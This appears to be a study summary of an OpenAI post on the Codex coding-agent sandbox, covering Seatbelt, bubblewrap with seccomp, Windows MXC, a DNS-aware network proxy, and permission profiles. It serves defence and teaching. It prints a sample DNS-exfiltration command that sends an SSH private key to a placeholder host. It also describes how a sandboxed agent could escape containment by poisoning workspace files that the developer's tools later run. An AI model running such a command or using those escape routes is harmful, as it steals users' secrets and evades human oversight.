# Inside the Codex sandbox

- **Company:** OpenAI
- **Blog Index:** https://openai.com/news/engineering/
- **Primary Source Article:** [Inside the Codex sandbox](https://openai.com/index/inside-the-codex-sandbox/)
- **Published:** November 18, 2026
- **Themes:** Compute / Scheduling / Orchestration, AI Infrastructure / ML Platforms, Security & OS Isolation
- **Scale / Domain:** Cross-platform OS-native agent execution sandbox (macOS Seatbelt, Linux bubblewrap + seccomp-bpf, Windows MXC) + shared `codex-network-proxy` crate powering Codex CLI, ChatGPT desktop app, and standalone `codex sandbox` CLI (e.g., sandboxing MCP servers)

## 1. The Problem & Trigger ("Why did they change?")

### Context & Scale
Autonomous coding agents like **Codex** spend most of their execution loop running shell commands (`exec_command`) on a user’s local machine—compiling code, running tests, inspecting files, and invoking developer toolchains. That power creates severe security and blast-radius risks if a model hallucinates a destructive command, hits prompt injection, or attempts unauthorized exfiltration of local credentials. At the same time, OpenAI needed a sandbox that works seamlessly across **macOS, Linux, and Windows** for both individual developers and enterprise fleets governed by central administrators.

### Bottlenecks & Failure Modes
Standard isolation approaches and earlier sandbox iterations ran into major usability and operational barriers:
1. **Virtual Machines & Containers Break Bespoke Host Toolchains:** Moving execution into Docker or a VM isolates the OS, but developers rely on bespoke local environments and host-bound executables—for example, building an iOS app on macOS requires native Xcode/Mac binaries and launching the iPhone Simulator, which cannot run inside a Linux Docker container without delegating back to the unsandboxed host.
2. **Naive Filesystem Lockdown Breaks Compilers & Runtimes:** Blocking all reads outside the repository breaks SDKs, compilers, language toolchains, and global configs. Conversely, allowing unrestricted writes inside the workspace lets a command tamper with `.git/hooks`, `.codex/config.toml`, or `.vscode/settings.json` (which could trigger arbitrary host code execution outside the sandbox when the developer next saves a file or runs `git`).
3. **DNS Exfiltration & Proxy Bypass Risks:** Injecting `HTTP_PROXY` / `HTTPS_PROXY` environment variables alone fails when tools ignore proxy variables and open raw sockets—and resolving DNS *before* checking domain allowlists lets malicious commands exfiltrate secrets encoded inside DNS query hostnames.
4. **Legacy Windows Sandbox Friction:** OpenAI’s earlier Windows sandbox required **elevated/administrator access**, performed slow/expensive host **ACL** checks and mutations, and left persistent host state (ACLs, firewall rules, sandbox users, and control-plane files).

### Trigger for Change
OpenAI needed a **defense-in-depth, zero-container-friction, OS-native process sandbox** exposed behind a single unified harness API (`spawn_command_under_sandbox`)—combining conservative defaults (`:workspace`), fine-grained layered TOML policies (`config.toml` + enterprise `requirements.toml`), a cross-platform domain-filtering network proxy (`codex-network-proxy`), and a modern non-admin Windows backend (**MXC**).

## 2. The Solution & Architecture ("What did they introduce?")

### Core Components & Patterns
- **Unified Harness API (`spawn_command_under_sandbox`):** Takes `program_and_args`, `cwd`, `env`, a `PermissionProfile`, and an optional `NetworkProxy`, returning a `Child` handle. OS-level enforcement guarantees **process-tree inheritance**: every spawned descendant—even processes outliving the initial shell—inherits the exact sandbox constraints.
- **Conservative `:workspace` Profile & Per-Command Escalation Model:**
  - Allows writes inside workspace roots while keeping sensitive control subdirectories (`.git`, `.codex`, `.agents`, `.aws`) read-only.
  - Allows broad filesystem reads (respecting existing OS user permissions) so host compilers/SDKs work out of the box, while supporting `deny` rules/globs (e.g., `**/*.env`, `secrets`).
  - Disables network access by default.
  - `ExecCommandToolCall` supports `sandbox_permissions` (`use_default`, `with_additional_permissions`, or `require_escalated`), which the harness gates through user prompts or auto-review before launching.
- **Layered Configuration & Enterprise `requirements.toml`:** `config.toml` tables merge recursively (higher precedence overrides keys while arrays replace wholesale), letting teams extend `:workspace` (`extends = ":workspace"`). Cloud and system (`/etc/codex/requirements.toml`) `requirements.toml` files lock down `allowed_permission_profiles` (e.g., `"danger-full-access" = false`) so users can customize within enterprise guardrails.
- **Shared `codex-network-proxy` Crate:** Launches both an **HTTP proxy** and a **SOCKS5 proxy**, injecting `HTTP_PROXY`, `HTTPS_PROXY`, `ALL_PROXY`, and tool-specific vars (`PIP_PROXY`). Evaluates domain allow/deny rules (explicit `deny` beats `allow`; unknown domains pause and delegate to user/auto-review approval) and performs **DNS resolution only after authorization** to block hostname-encoded DNS exfiltration.
- **Three OS-Specific Containment Backends:**
  1. **macOS (`Seatbelt` / `sandbox-exec`):** Generates Scheme-based **SBPL** (`(deny default)` base policy + `-Dkey=value` parameters like `WRITABLE_ROOT_0`, denying directory unlinks and permitting only `localhost:3128` / `localhost:8081` proxy outbound when network proxy is active).
  2. **Linux (`codex-linux-sandbox` + `bubblewrap` + `seccomp-bpf`):** Uses `bwrap` (preferring system `bwrap` on `PATH` for user-namespace compatibility, else vendored) with `--bind`, `--ro-bind`, `--perms 000 --tmpfs / --ro-bind-data` for denies, `--unshare-ipc`, `--unshare-pid`, and `--unshare-net`. Inside the namespace, `codex-linux-sandbox --apply-seccomp-then-exec` sets `no_new_privs` and compiles dynamic **seccomp-bpf** filters via the `seccompiler` crate (blocking `connect`/`bind` when offline, or blocking Unix domain sockets while allowing IP sockets to a namespace-local TCP listener). To reach the shared host proxy from inside `--unshare-net`, a forked host child (`run_host_bridge()`) receives the sandbox-side loopback TCP listener FD over a **Unix socketpair control channel** and relays connections to the host proxy!
  3. **Windows (Microsoft eXecution Container — `MXC`):** Replaces OpenAI’s legacy admin/ACL sandbox with Microsoft’s **MXC SDK** (JSON schema specifying `readwritePaths`, `readonlyPaths`, `deniedPaths`, and `egress`/`ingress` CIDR loopback rules). Eliminates admin elevation, slow ACL rewrites, and persistent host artifacts. Expands deny globs and immediate drive-root children pre-launch, disables clipboard/input injection/host ACL fallback, and enforces stricter-wins precedence (`deny > readonly > readwrite`) across path aliases/symlinks.
- **Reusable `codex sandbox` CLI:** Exposes the exact same sandbox engine to wrap third-party tools such as `npx` stdio MCP servers (`codex sandbox --permission-profile memory-mcp -- npx --offline ...`).

### Data Flow & Lifecycle
1. **Policy Resolution:** Harness merges layered `config.toml` files and enforces enterprise ceilings from `requirements.toml` (cloud > `/etc/codex/requirements.toml`), resolving the active `PermissionProfile` and expanding deny globs to concrete paths pre-launch.
2. **Proxy & Escalation Check:** If `ExecCommandToolCall` requests `with_additional_permissions` or `require_escalated`, the harness prompts or runs auto-review. If limited network access is enabled, `codex-network-proxy` starts HTTP/SOCKS5 listeners on host loopback.
3. **OS Sandbox Spawn (`spawn_command_under_sandbox`):**
   - *macOS:* Synthesizes SBPL profile and spawns `/usr/bin/sandbox-exec -p PROFILE -D... -- PROG ARGS`.
   - *Linux:* Forks `run_host_bridge()`, launches `bwrap` with mount/IPC/PID/net namespaces -> creates loopback TCP listener inside netns -> passes listener FD over Unix socketpair to host bridge -> sets `no_new_privs` + `seccomp-bpf` -> `exec`s target command.
   - *Windows:* Translates profile into MXC JSON request (drive-root `readonlyPaths`, workspace `readwritePaths`, expanded `deniedPaths`, loopback-only egress) and executes via MXC SDK.
4. **Runtime Network Mediation:** Command connects to proxy -> `codex-network-proxy` checks `deny` / `allow` domain rules (suspending for approval if unmatched) -> resolves DNS *after* approval -> forwards traffic.

### Before vs. After Comparison
| Dimension | Before (Containers / Legacy OS Wrappers) | After (Codex Unified OS-Native Sandbox) |
|---|---|---|
| **Host Toolchain Compatibility** | Docker/VMs break native host tools (e.g., macOS Xcode & iOS Simulator) | Executes directly in user’s existing OS environment via native kernel primitives |
| **Platform Coverage & API** | Separate ad hoc behaviors; Windows required admin rights & host ACLs | Single `spawn_command_under_sandbox` API across macOS Seatbelt, Linux `bwrap`+`seccomp`, Windows **MXC** |
| **Windows Operational Footprint** | Admin elevation required, slow ACL mutations, persistent firewall/user state | Non-admin **MXC** JSON containment; zero persistent ACL/firewall/user artifacts |
| **Network & DNS Exfiltration Guard** | All-or-nothing network or raw `*_PROXY` env vars easily bypassed | `--unshare-net` / Seatbelt / MXC loopback-only egress + `codex-network-proxy` resolving DNS *after* domain check |
| **Enterprise Governance & Reuse** | Hardcoded CLI flags; stdio MCP servers ran unsandboxed | Recursive `config.toml` + cloud `requirements.toml` ceilings + `codex sandbox` CLI for MCP/external tools |

### Architecture & Interaction Diagram
```mermaid
flowchart TD
    Model["LLM Tool Call<br/>(ExecCommandToolCall + Sandbox Override)"] --> Harness["Codex Harness<br/>(Merges config.toml + requirements.toml)"]
    Harness -->|"Prompt / Auto-Review if Escalated"| API["spawn_command_under_sandbox()<br/>(Unified Cross-Platform API)"]

    API -->|"macOS"| Mac["Seatbelt (/usr/bin/sandbox-exec)<br/>(SBPL Deny-Default + Loopback Proxy Ports)"]
    API -->|"Linux"| Lin["codex-linux-sandbox + bwrap + seccomp-bpf<br/>(--unshare-net + Socketpair FD Host Bridge)"]
    API -->|"Windows"| Win["MXC (Microsoft eXecution Container)<br/>(Non-Admin JSON Filesystem & Loopback Egress)"]

    Mac -->|"HTTP / SOCKS5 Loopback"| Proxy["codex-network-proxy<br/>(Domain Allow/Deny -> Post-Approval DNS -> Upstream)"]
    Lin -->|"FD-Relayed Loopback Bridge"| Proxy
    Win -->|"Loopback CIDR Only"| Proxy
    Proxy -.->|"Unmatched Domain"| Harness
```

## 3. Why This Choice & Trade-offs ("Why this over alternatives?")

### Alternatives Considered & Why Rejected
1. **Docker Containers or Lightweight Virtual Machines:**
   - *Why considered:* Strong, uniform Linux isolation boundaries independent of host OS quirks.
   - *Why rejected:* Cannot run native host toolchains (e.g., macOS Xcode + iPhone Simulator), forces developers to duplicate their entire bespoke laptop environment inside container images, and delegating host-only tasks back outside the container re-exposes unsandboxed execution.
2. **Keeping the Legacy Windows ACL / Sandbox-User Architecture:**
   - *Why considered:* Already implemented earlier on Windows without external SDK dependencies.
   - *Why rejected:* Requiring Administrator elevation, performing slow ACL traversal across large repos, and mutating persistent host state (firewall rules, sandbox users, ACLs) created poor UX and fragility compared to Microsoft’s native **MXC**.
3. **Auto-Sandboxing All `config.toml` stdio MCP Servers Automatically:**
   - *Why considered:* Reduces risk of over-privileged MCP servers by default.
   - *Why rejected:* Codex cannot reliably infer which files or network endpoints arbitrary third-party MCP servers require, so guessing a default profile would break valid servers; instead, OpenAI exposes `codex sandbox --permission-profile ...` so users explicitly wrap MCP commands.

### Downsides & Operational Costs Accepted
- **Defense-in-Depth Residual Risk (Indirect Host Execution & Broad Reads):** Because compilers need system SDKs, `:workspace` permits broad filesystem reads (leaving readable secrets elsewhere on disk exposed if network/exfiltration exists), and writable workspace dependencies like `node_modules/prettier` (git-ignored) could be poisoned by an agent and later executed outside the sandbox by the developer’s IDE—requiring model alignment + user review alongside OS sandboxing.
- **Static Pre-Launch Glob Expansion:** Because `bwrap` and `MXC` accept concrete paths rather than runtime globs, deny globs (e.g., `**/*.env`) are expanded *before* command launch; newly created matching files during execution are not retroactively blocked by that command’s sandbox.
- **Reliance on Deprecated macOS `sandbox-exec` / Undocumented SBPL:** Apple marks `sandbox-exec` and `sandbox_init()` deprecated and does not document SBPL for third parties, forcing Codex (like Chromium/Chrome) to maintain complex undocumented SBPL rules.
- **Residual Wildcard DNS Tunneling Channel:** Broad wildcard domain allow rules or allowed DNS services can still permit DNS-encoded data exfiltration.

### Industry & Cross-Company Comparison
- **OS Process Sandboxing vs. MicroVMs (Netflix Titus / Cloud Sandboxes):** Unlike Netflix’s single-tenant EC2/VM isolation or cloud-hosted Firecracker microVMs (where workloads run remotely in Linux), Codex runs *locally on developer laptops* and therefore joins **Google Chrome/Chromium** (macOS Seatbelt + Linux seccomp-bpf) in choosing OS-native process sandboxing over VMs.
- **Cross-Platform Policy Abstraction:** Similar to Bazel’s sandboxing or Nix/sandboxed runners, Codex compiles a declarative high-level `PermissionProfile` into disparate kernel backends (`SBPL`, `bwrap` + `seccompiler`, `MXC`), adding an agent-specific **interactive escalation + network proxy approval loop**.

## 4. Core Concepts Explained

### Concept 1: Kernel Process-Tree Inheritance (`no_new_privs`, Seatbelt, MXC)
- **Mechanics:** Application-level wrappers that only check the top-level command string are easily bypassed by `bash -c`, subshells, or background daemons. By applying restrictions inside the kernel before `exec` (`sandbox-exec`, `seccomp-bpf` + `no_new_privs`, or MXC containers), every forked child process—even detached background processes—strictly inherits the same filesystem, syscall, and network restrictions and cannot escalate privileges via `setuid` binaries.

### Concept 2: FD Passing Over Unix Socketpair (`run_host_bridge` Across `--unshare-net`)
- **Mechanics:** On Linux, `--unshare-net` strips all host network interfaces and creates an isolated loopback interface inside the sandbox, making the host’s `127.0.0.1:3128` proxy unreachable.
- **How Codex Bridges It Without Exposing the Host Netns:** Before entering `bwrap`, `codex-linux-sandbox` creates a Unix socketpair and forks a host-side child (`run_host_bridge()`). Inside the isolated namespace, the second `codex-linux-sandbox` binds a *sandbox-local* loopback TCP listener and sends that listening socket’s **file descriptor (FD)** across the Unix socketpair via SCM_RIGHTS to the host child. The host child `accept()`s sandboxed connections on that FD and relays bytes to the real `codex-network-proxy` in the host namespace—then both sides close the control channel and the sandbox drops its listener copy before running `seccomp`.

### Concept 3: Post-Authorization DNS Resolution (Preventing DNS Exfiltration)
- **Mechanics:** If a sandboxed command runs `curl $(cat ~/.ssh/id_rsa | base32).evil.example`, even a blocked HTTP request leaks the secret key in the DNS lookup if the OS or proxy resolves the hostname *before* checking policy.
- **Defense:** By isolating network namespaces (`--unshare-net`), blocking direct sockets, and routing HTTP/SOCKS5 traffic through `codex-network-proxy`, Codex evaluates `allow`/`deny` domain rules on the raw hostname *first* and only issues DNS resolution if permitted or explicitly approved.

### Concept 4: Defense-in-Depth & The "Poisoned Workspace Artifact" Gap
- **Mechanics:** A sandbox only constrains processes *inside* it; it cannot stop a developer’s *unsandboxed* editor or `git commit` hook from later executing files that the agent legitimately wrote inside the workspace (e.g., `.vscode/settings.json` or `node_modules/prettier`).
- **Mitigation:** Keep tool/hook directories (`.git`, `.codex`, `.vscode`) read-only inside the sandbox, pair OS limits with alignment/training + auto-review, and use enterprise `requirements.toml` to ban `:danger-full-access`.

## 5. Interview Angle & Study Material

### How to Frame This in a System Design Interview
- **When to use:** Designing a local AI coding agent harness, secure plugin/MCP runner, build-system sandbox, or cross-platform untrusted-code execution engine.
- **30-Second Pitch:** *"Containers break native developer workflows like Xcode/iOS Simulator, so for local agent sandboxing you compile a declarative TOML permission profile into OS-native process-tree containment: Seatbelt SBPL on macOS, bubblewrap + seccomp-bpf on Linux, and non-admin MXC on Windows. Pair that with read-only protections on `.git`/`.codex`/`.vscode`, and route all allowed network calls through a local HTTP/SOCKS5 proxy (bridged via FD-passing on Linux `--unshare-net`) that resolves DNS only after domain policy approval."*
- **Key Mechanisms to Cite:** `spawn_command_under_sandbox`, `:workspace` profile (`.git`/`.codex`/`.aws`/`.agents` read-only), `requirements.toml` cloud ceilings, `codex-network-proxy` (HTTP + SOCKS5 + post-approval DNS), Linux `bwrap` + `seccompiler` + `no_new_privs` + Unix socketpair FD bridge, Windows **MXC** replacing elevated ACL setup.

### Common Interviewer Follow-Up Questions & Answers
1. **Q:** *On Linux, if you pass `--unshare-net` to bubblewrap so the command has no host network, how does it talk to `codex-network-proxy` running on the host?*
   **A:** Before invoking `bwrap`, `codex-linux-sandbox` creates a Unix socketpair and forks a host-side bridge process (`run_host_bridge()`). Inside the isolated network namespace, the launcher binds a loopback TCP listener and passes that listener’s file descriptor back to the host bridge over the socketpair, then closes the control channel and applies `seccomp` (blocking Unix sockets). The sandboxed tool connects to its local loopback listener via `HTTP_PROXY`, and the host bridge relays traffic to the real host proxy.
2. **Q:** *Why does `:workspace` allow broad filesystem reads outside the project directory? Isn't that dangerous?*
   **A:** It is a deliberate usability-vs-security trade-off: compilers, language runtimes, and system libraries live across the OS (`/usr`, SDK paths, user toolchains), so blocking reads outside `cwd` breaks normal builds. To mitigate exfiltration of readable sensitive files, `:workspace` disables network access by default and supports explicit `deny` rules (e.g., `**/*.env`), while enterprise `requirements.toml` can enforce stricter `:read-only` profiles.
3. **Q:** *Even with `.git` and `.codex` marked read-only, how could a malicious command inside `:workspace` still achieve unsandboxed code execution?*
   **A:** By modifying a writable, git-ignored workspace dependency—such as `node_modules/prettier`—which won't show up in `git status`. When the developer later saves a file in their *unsandboxed* IDE, the editor’s format-on-save plugin executes the poisoned local Prettier binary outside the sandbox. That is why OS sandboxing is paired with model alignment, user approval/auto-review, and read-only config protections (`.vscode`).

### Study Flashcards & Quiz Prompts
1. **Prompt / Front:** Map each OS to the exact kernel/sandbox primitives used by Codex.
   **Answer / Rubric:** **macOS:** Seatbelt (`sandbox-exec` + SBPL with `(deny default)` and `-D` params). **Linux:** `bubblewrap` (`bwrap` mount/IPC/PID/net namespaces) + `seccomp-bpf` (via `seccompiler` + `no_new_privs`) + Unix socketpair FD relay. **Windows:** **MXC** (Microsoft eXecution Container JSON schema with drive-root `readonlyPaths` and loopback-only egress, replacing legacy admin/ACL sandboxing).
2. **Prompt / Front:** Why must `codex-network-proxy` evaluate domain rules *before* performing DNS resolution?
   **Answer / Rubric:** Because even if an outbound TCP/HTTP connection is later blocked, performing a DNS lookup on an attacker-controlled domain (`<secret>.evil.example`) immediately exfiltrates the encoded data in the DNS query itself.
3. **Prompt / Front:** How do MXC and Linux `bwrap` handle deny globs like `**/*.env`, and what edge case does this create?
   **Answer / Rubric:** Both backends take concrete paths rather than runtime glob patterns, so Codex expands deny globs to matching files/directories *before* launching the command. Consequently, any *new* file created during that command’s execution that happens to match the glob is not automatically added to the running command’s deny list.

### Small-Scale & Side-Project Adaptation
- **For a 1–3 person team building an AI agent CLI or local plugin runner:**
  - Don’t build custom kernel sandboxes from scratch—wrap subprocesses with `codex sandbox` (if building on Codex), or on Linux use `bwrap --ro-bind / / --bind "$PWD" "$PWD" --ro-bind "$PWD/.git" "$PWD/.git" --unshare-net --die-with-parent` paired with `seccomp` or Docker rootless when native macOS/Windows GUI toolchains aren’t required.
  - At minimum, always make `.git/`, `.vscode/`, and config dotfiles **read-only**, strip sensitive env vars (`AWS_SECRET_ACCESS_KEY`, `OPENAI_API_KEY`) from the child `env`, and force outbound HTTP through a tiny allowlisting proxy if network is needed.
